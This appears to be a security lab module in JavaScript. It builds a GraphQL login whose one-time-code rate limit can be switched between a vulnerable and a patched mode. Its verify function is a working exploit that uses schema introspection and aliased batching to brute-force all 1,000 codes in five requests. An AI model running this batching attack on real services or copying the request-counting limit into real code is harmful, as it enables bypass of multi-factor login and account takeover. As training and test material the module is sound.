// Reference lab: a GraphQL login with a 3-digit one-time code. The rate limit counts HTTP
// REQUESTS per pending login (5). Vulnerable: one request may carry hundreds of aliased
// verifyOtp operations, so 5 requests test the whole code space. Patched: the limit counts
// verifyOtp ATTEMPTS (aliases included), so batching gains nothing.
import { randomInt, randomUUID } from 'node:crypto';
import { client, json, parseBody, serve } from './_kit.mjs';
import { parse } from './_graphql.mjs';

export const meta = { playbook: 'graphql-introspection-batching' };
const LIMIT = 5;
const SCHEMA = {
  queryType: { name: 'Query' },
  mutationType: { name: 'Mutation' },
  types: [
    { kind: 'OBJECT', name: 'Query', fields: [{ name: 'status' }] },
    { kind: 'OBJECT', name: 'Mutation', fields: [{ name: 'verifyOtp', args: [{ name: 'code' }] }] },
    { kind: 'OBJECT', name: 'OtpResult', fields: [{ name: 'ok' }, { name: 'token' }] },
  ],
};
const project = (sel, v) =>
  Array.isArray(v) ? v.map((x) => project(sel, x)) : v && typeof v === 'object' && sel ? Object.fromEntries(sel.map((s) => [s.alias, project(s.selections, v[s.name] ?? null)])) : v;

export function start({ patched }) {
  const pending = new Map(); // pendingToken -> { code, used }
  const sessions = new Set();
  return serve((req, res, url, raw) => {
    const { body } = parseBody(req, raw);
    if (req.method === 'POST' && url.pathname === '/api/login') {
      if (body?.username !== 'quinn' || body?.password !== 'quinn-ref-2026') return json(res, 401, { error: 'invalid credentials' });
      const pendingToken = randomUUID();
      pending.set(pendingToken, { code: String(randomInt(1000)).padStart(3, '0'), used: 0 });
      return json(res, 200, { mfaRequired: true, pendingToken, hint: 'POST /graphql mutation verifyOtp(code) with header X-Pending-Token' });
    }
    if (req.method === 'GET' && url.pathname === '/api/me') {
      const t = /^Bearer (.+)$/.exec(req.headers.authorization ?? '')?.[1];
      return t && sessions.has(t) ? json(res, 200, { user: 'quinn', vault: 'QUINN-VAULT-MARKER' }) : json(res, 401, { error: 'login required' });
    }
    if (url.pathname !== '/graphql' || req.method !== 'POST' || typeof body?.query !== 'string') return json(res, 404, { error: 'not found' });
    let doc;
    try {
      doc = parse(body.query);
    } catch (e) {
      return json(res, 400, { errors: [{ message: e.message }] });
    }
    if (doc.operation === 'query') return json(res, 200, { data: project(doc.selections, { __schema: SCHEMA, status: 'ok' }) });
    const p = pending.get(req.headers['x-pending-token'] ?? '');
    if (!p) return json(res, 401, { errors: [{ message: 'login first: X-Pending-Token required' }] });
    const attempts = doc.selections.filter((s) => s.name === 'verifyOtp');
    p.used += patched ? attempts.length : 1;
    if (p.used > LIMIT) return json(res, 429, { errors: [{ message: 'too many attempts, try again later' }] });
    const data = {};
    for (const s of attempts) {
      const ok = String(s.args.code) === p.code;
      let token = null;
      if (ok) {
        token = randomUUID();
        sessions.add(token);
      }
      data[s.alias] = project(s.selections, { ok, token });
    }
    return json(res, 200, { data });
  });
}

export async function verify(base) {
  const http = client(base);
  const login = async () => (await http('POST', '/api/login', { body: { username: 'quinn', password: 'quinn-ref-2026' } })).json.pendingToken;
  const gql = (pt, query) => http('POST', '/graphql', { headers: { 'x-pending-token': pt }, body: { query } });
  const intro = await gql('', '{ __schema { mutationType { name } types { name fields { name } } } }');
  const hasOtp = intro.text.includes('verifyOtp');
  // control: one guess per request is cut off after the limit
  const p1 = await login();
  let lastSingle;
  for (let i = 0; i <= LIMIT; i++) lastSingle = await gql(p1, `mutation { verifyOtp(code: "${String(i).padStart(3, '0')}") { ok } }`);
  // batching: 200 aliased guesses per request, 5 requests = the whole 000-999 space
  const p2 = await login();
  let token;
  let statuses = [];
  for (let r = 0; r < LIMIT && !token; r++) {
    const aliases = Array.from({ length: 200 }, (_, k) => {
      const c = String(r * 200 + k).padStart(3, '0');
      return `a${c}: verifyOtp(code: "${c}") { ok token }`;
    }).join(' ');
    const out = await gql(p2, `mutation { ${aliases} }`);
    statuses.push(out.status);
    token = Object.values(out.json?.data ?? {}).find((x) => x?.ok)?.token;
  }
  const me = token ? await http('GET', '/api/me', { token }) : undefined;
  return {
    control: hasOtp && lastSingle.status === 429,
    controlEvidence: `introspection shows verifyOtp: ${hasOtp}; single guess #${LIMIT + 1} → ${lastSingle.status}`,
    ok: me?.status === 200 && me.text.includes('QUINN-VAULT-MARKER'),
    evidence: `batched requests ${statuses.join(',')}; ${token ? 'code found, /api/me ' + me.status : 'no code found'}`,
    steps: ['probe-introspection', 'enumerate-mutations', 'batch-brute'],
  };
}
